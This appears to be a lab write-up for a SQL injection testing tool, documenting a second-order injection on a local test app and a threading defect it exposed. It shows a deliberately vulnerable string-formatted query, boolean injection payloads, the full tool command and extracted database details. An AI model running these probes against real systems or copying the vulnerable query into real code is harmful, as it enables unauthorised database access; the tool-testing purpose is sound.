# LAB-09 — Second-order injection

**Targets** write `http://127.0.0.1:8000/mysql/profile/set?nick=…`, read `http://127.0.0.1:8000/mysql/profile`
**Transcript** [`../transcripts/LAB-09-mysql-second-order.txt`](../transcripts/LAB-09-mysql-second-order.txt)

## The sink

The endpoint that takes the input is **not** the endpoint that is vulnerable.
The write is properly parameterised:

```python
cur.execute("UPDATE profiles SET nickname=%s WHERE username='wiener'", (nick,))
```

A scanner watching this response sees nothing: no error, no content change, no
timing difference. The flaw is where the stored value is read back:

```python
nick = rows[0][0]
q = "SELECT id,name,category,price FROM products WHERE name = '%s'" % nick
```

Confirmed by hand — store, then fetch the *other* page:

```
nick=Gaming Mouse                       -> /mysql/profile 208 bytes
nick=Gaming Mouse' AND 1=2 AND 'a'='a   -> /mysql/profile 181 bytes
nick=Gaming Mouse' AND 1=1 AND 'a'='a   -> /mysql/profile 208 bytes
```

## The run

`--second-url` tells sqlex to score each probe against a different response than
the one the injected request returned:

```sh
sqlex -u "http://127.0.0.1:8000/mysql/profile/set?nick=Gaming Mouse" \
      --second-url "http://127.0.0.1:8000/mysql/profile" \
      -t B -b --flush-session --threads 4 --banner --current-user --current-db
```

## Result

```
[WARNING] --second-url requires sequential requests; ignoring --threads 4
[SUCCESS] 'nick' is vulnerable
  Evidence : true/false pair differentiated by Page Ratio; 5 independent
             arithmetic conditions reproduced the split

[INFO] banner: '8.4.11'
[INFO] current user: 'root@%'
[INFO] current database: 'shop'
```

Note the evidence differs from the first-order labs: `Page Ratio` only, no
`Content Length`. The write endpoint's own response never changes, so the split
is measured entirely on the second URL.

## Defects this lab exposed

With `--threads 4` the extraction came back quietly corrupted:

```
[INFO] banner: '..4.11'          (8.4.11)
[INFO] current database: 'qqqq'  (shop)
```

Right length, wrong characters. The payload lives in **shared server-side
state**: worker A stores its payload, worker B overwrites it, then A reads the
profile and scores its probe against B's payload. Concurrency is simply unsound
for this exchange.

The run is now forced sequential with the warning shown above
([FIXES.md #12](../FIXES.md)). The lab is what caught it — a single-threaded run
had been correct all along, so the bug only appeared when threads were raised.
